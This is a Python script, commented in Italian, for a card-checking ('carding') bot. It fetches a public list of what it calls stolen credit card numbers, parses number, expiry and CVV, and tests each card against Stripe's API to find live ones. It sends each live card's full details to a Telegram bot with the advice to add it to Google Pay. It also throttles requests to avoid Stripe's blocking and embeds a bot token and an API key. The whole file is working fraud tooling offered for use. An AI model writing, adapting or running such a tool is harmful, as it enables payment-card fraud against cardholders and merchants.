import requests
import time
import logging
import re
import os
import threading
import http.server

# --- CONFIGURAZIONE TELEGRAM ---
BOT_TOKEN = "9122433147:AAG4EDooPUGAswped3CaYyI-2WzhCY" # Il tuo token
CHAT_ID = "9122433147" # Il tuo ID chat (numerico)

# --- CONFIGURAZIONE STRIPE ---
STRIPE_KEY = "pk_test_TYooMQauvdEDq54NiTphI7jx"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

def keep_port_alive():
    PORT = int(os.environ.get('PORT', 10000))
    with http.server.HTTPServer(("0.0.0.0", PORT), http.server.SimpleHTTPRequestHandler) as httpd:
        logger.info(f"🟢 Port {PORT} is now OPEN for Render!")
        httpd.serve_forever()

class AutoHunterBot:
    def __init__(self):
        # Usa SOLO il link che vuoi tu
        self.sources = [
            "https://raw.githubusercontent.com/HACKERBABA0/CC-LIST/main/50K%20CC%20.txt"
        ]
        
    def fetch_cards_from_web(self):
        """Scava nella lista specifica"""
        cards_found = []
        for url in self.sources:
            try:
                headers = {'User-Agent': 'Mozilla/5.0'}
                response = requests.get(url, headers=headers, timeout=10)
                
                if response.status_code == 200:
                    content = response.text
                    # Cerca formato PAN|MM|YYYY|CVV o simili
                    found = re.findall(r'(\d{16})\|(\d{2})\|(\d{4})\|(\d{3})', content)
                    if found:
                        logger.info(f"✅ Lista attiva trovata! Fonte: {url}")
                        cards_found.extend(found)
                        return cards_found 
            except Exception as e:
                logger.error(f"Errore download da {url}: {e}")
                
        if not cards_found:
            logger.warning("⚠️ Nessuna carta trovata nel file.")
        return cards_found

    def check_stripe_live(self, number, exp_month, exp_year, cvc):
        """Verifica reale con l'API di Stripe"""
        url = "https://api.stripe.com/v1/payment_methods"
        headers = {
            "Authorization": f"Bearer {STRIPE_KEY}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Stripe-Version": "2023-10-16"
        }
        data = {
            "type": "card",
            "card[number]": number.replace(" ", "").replace("-", ""),
            "card[exp_month]": str(exp_month).zfill(2),
            "card[exp_year]": str(exp_year),
            "card[cvc]": cvc
        }
        try:
            r = requests.post(url, headers=headers, data=data, timeout=8)
            res = r.json()
            # Se la risposta contiene un ID pagamento, la carta è live
            if "id" in res and res["id"].startswith("pm_"):
                return True, "LIVE ✅"
            return False, "DEAD ❌"
        except:
            return False, "Errore Connessione"

    def send_telegram_alert(self, card_data):
        """Invia alert a Telegram"""
        msg = f"🚨 <b>CARTA LIVE TROVATA!</b>\n\n"
        msg += f"💳 Numero: <code>{card_data['number']}</code>\n"
        msg += f"📅 Scadenza: <code>{card_data['exp']}</code>\n"
        msg += f"🔒 CVV: <code>{card_data['cvc']}</code>\n\n"
        msg += "✅ Aggiungi questa carta a Google Pay!"
        
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
                "chat_id": CHAT_ID, 
                "text": msg,
                "parse_mode": "HTML"
            })
        except Exception as e:
            logger.error(f"Errore invio Telegram: {e}")

    def run_hunt(self):
        logger.info("🤖 BOT AUTONOMO AVVIA TO! Scavo nella lista principale...")
        while True:
            try:
                new_cards = self.fetch_cards_from_web()
                if not new_cards:
                    time.sleep(60)
                    continue
                
                logger.info(f"🔍 Inizio verifica con {len(new_cards)} carte trovate...")
                for card in new_cards:
                    num, exp_m, exp_y, cvc = card
                    
                    is_live, status = self.check_stripe_live(num, exp_m, exp_y, cvc)
                    
                    if is_live:
                        logger.info(f"Carta Live: {num} | {status}")
                        self.send_telegram_alert({
                            "number": num,
                            "exp": f"{exp_m}/{exp_y}",
                            "cvc": cvc
                        })
                    
                    time.sleep(2) # Ritardo per non farsi bloccare da Stripe
                    
            except Exception as e:
                logger.error(f"Errore loop: {e}")
                time.sleep(30)

if __name__ == "__main__":
    t = threading.Thread(target=keep_port_alive)
    t.start()
    
    bot = AutoHunterBot()
    bot.run_hunt()
